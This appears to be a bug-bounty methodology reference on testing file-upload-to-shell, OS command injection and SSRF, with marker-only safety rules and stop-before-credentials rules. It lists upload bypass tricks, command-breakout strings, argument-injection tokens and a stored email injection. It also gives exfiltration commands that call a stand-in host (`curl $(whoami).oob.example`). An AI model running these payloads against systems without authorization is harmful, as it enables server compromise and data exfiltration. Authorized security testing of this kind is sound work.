# SHELL-CLASS TESTING: UPLOAD / COMMAND INJECTION / SSRF (references/shell-rce.md)

Operationalizes Core §7 (safety anchors). Shell-class bugs have the highest impact ceiling
("full control over the server") and the strictest safety discipline: marker payloads only,
stop before credentials, immediate stop on degradation.

---

## 1. GATES (before any shell-class test)

- [ ] Program brief allows this asset and test class (file upload features in scope?).
- [ ] Your test accounts only; nothing that touches other users' data.
- [ ] Payload inventory for this session: every payload you plan to send, reviewed against
      Core §7.1 (markers allowed; destructive/persistent prohibited).
- [ ] Cleanup plan: uploaded marker files must be removable; if deletion is not possible
      through the app, say so in the report (do not leave artifacts silently).
- [ ] OOB endpoint ready (unique subdomain per probe; Interactsh/Collaborator or equivalent).

## 2. FILE UPLOAD -> SHELL (7-class bypass matrix)

Order: baseline first, then cheapest bypass, then matrix. Evidence at every step.

0. **Baseline (required first)**: upload a legitimate file; find WHERE it is served
   (response URL/path); check execution behavior of the serving path (does the server
   execute anything there?). This anchors every later test.
1. **Content-Type trust**: flip the multipart part's Content-Type (image/png) while keeping
   a marker payload body.
2. **Execution path**: upload to a different directory via path traversal in the filename
   (traversal + upload = chain), targeting a path that executes.
3. **Blacklist gaps**: alternative extensions (.php5, .phtml, .shtml, .asp, .aspx, .jsp...),
   case tricks (.pHp), multi-extension (shell.php.jpg), trailing chars (shell.php.),
   encoded (%2E), semicolon (shell.asp;.jpg), null-byte (legacy), unicode multibyte,
   non-recursive strip (shell.p.phphp — the inner strip re-forms .php).
4. **Config override**: upload .htaccess (Apache) / web.config (IIS) mapping an innocuous
   extension to execution. High impact; verify serving behavior, clean up after.
5. **Polyglot**: payload in EXIF/metadata of a valid image (JPEG+PHP polyglot) when magic-
   byte validation is enforced. Tools: ExifTool-style insertion — generate locally.
6. **Race condition (TOCTOU)**: upload-then-delete flows (antivirus checks, temp moves) with
   concurrent GET bursts at the target path. Bounded bursts only (Core §7); document window
   size. URL-based uploads with pseudo-random dirs (uniqid-style): compute the namespace
   entropy locally (Core §6) before brute-forcing anything.
7. **Non-RCE outcomes still count** (lower severity, real): SVG/HTML upload -> stored XSS
   (same-origin), XML formats -> XXE, PUT method enabled (check via OPTIONS) -> direct write.

**Proof-of-concept discipline**: marker file containing `<?php echo '<UNIQUE-TOKEN>'; ?>`
(echo, never system()). Evidence = upload request + GET of the marker showing the token.
If you can execute echo, you have proven RCE — the report states full-shell impact as an
assessment ("attacker can execute arbitrary code"), demonstrated with the marker only.

## 3. OS COMMAND INJECTION (3 detection channels + classes)

**Channel 1 — in-band marker** (cheapest): inject `& echo <UNIQUE-TOKEN> &` (close trailing
context with a separator so the original command still parses). Look for the token.
**Channel 2 — OOB** (most deterministic for blind): `& nslookup <TOKEN>.oob.example &` /
`curl $(whoami).oob.example`. OOB wins because payloads execute in any of 4 contexts (app,
subprocess, async background job, internal service). Exfil-lite via DNS labels only —
never pull real secrets; `whoami`/`uname` output in a label is enough proof.
**Channel 3 — time-based** (fallback when egress is blocked): `& sleep 7 &` style with
N>=5 runs, median + jitter (validation-loop §4). Remember the async trap: delay can appear
as truncated/missing data, not slower responses.

**Breakout decision table** (quoted context first):
| Context | Breakout |
|---|---|
| Inside double quotes | `"; <cmd> ;"` or backtick/`$()` inside quotes |
| Inside single quotes | `'; <cmd> ;'` |
| Bare argument | `; <cmd> ;` / `| <cmd>` / `&& <cmd>` / `|| <cmd>` / newline (0x0a) |
| Windows | `& <cmd> &`, `| <cmd>` |

**Argument injection (CWE-88)** — distinct class: you cannot add a command, only ARGUMENTS.
Probe: find tool-invoking params (convert, export, `-resize`, `find -exec`, git, ffmpeg),
add argument-shaped tokens (`-exec id ;`, `--config=/path`, `--output=...`). Mitigation
knowledge for the report: escapeshellarg fixes this; escapeshellcmd does not.

**Second-order (stored) injection**: email field accepting `attacker+$(whoami|{xxd,-p})@...`
style strings, executed later by mail/notification/password-reset features. Fully
non-destructive (result arrives in YOUR mailbox). Cheap and under-tested — try early.

**Automation rule**: manual verification FIRST; automated injection frameworks (Commix-class)
only after a manual confirmation exists, and bounded — premature automation trips rate
limits/WAFs and burns the target (and your access).

## 4. SSRF -> CLOUD METADATA (stop-before-credentials)

- Gate first: can the target reach metadata at all? Is IMDSv1 (stateless GET) or IMDSv2
  (token via PUT + headers) enforced? A stateless-GET-only primitive (URL fetch, iframe,
  webhook) CANNOT defeat IMDSv2 — if v2 is enforced, the credential chain dies there; the
  finding downgrades to internal-SSRF (still valuable: map internal services).
- Safe proof: make the target fetch a NON-credential metadata path (ami-id, instance-id,
  /computeMetadata/v1/project/) or an attacker-visible callback; STOP before any
  /security-credentials/ or token endpoint. Never harvest or store cloud credentials.
- GCP note: metadata requires `Metadata-Flavor: Google` header — another v2-style gate
  (headers needed = SSRF-only primitives fail).
- Fertile surfaces: document converters (HTML->PDF), image processors, URL import,
  webhooks, `SELECT * FROM url(...)` SQL features, PDF renderers.
- Report: describe the credential chain as narrative impact (with IMDS version stated),
  demonstrated up to the safe boundary.

## 5. N-DAY PRE-AUTH MEMORY-CORRUPTION (fingerprint & report — no weaponized test)

For disclosed pre-auth RCEs that run before application code (PHP2Shell class: 2 CVEs,
CVSS 9.2, in-the-wild exploitation before patch; exploit requires memory-corruption stages
that can crash workers on failure):
1. Fingerprint version (tech-stack §3.2), compare to the fixed-version list (freshness §4).
2. If vulnerable: report version exposure + advisory + in-the-wild note. NO exploit
   attempts: crash risk = availability violation (Core §7), and the bug runs pre-auth
   pre-app-code — not a bug-bounty testing surface.
3. Same rule for any CVE whose PoC is memory-corruption-based or DoS-adjacent.

## 6. EVIDENCE CAPTURE PER CLASS

- Upload: request.txt (multipart bytes), response.txt, GET-of-marker response, deletion note.
- Cmdi: probe request + (in-band: response with token | OOB: callback log with timestamp +
  unique label | timing: N-run latency table + median).
- SSRF: request.txt (the fetch primitive), response.txt (non-sensitive metadata/callback
  hit), note of IMDS version and the safe-boundary explanation.
- Every class: one-line differential in meta.md (validation-loop §3).
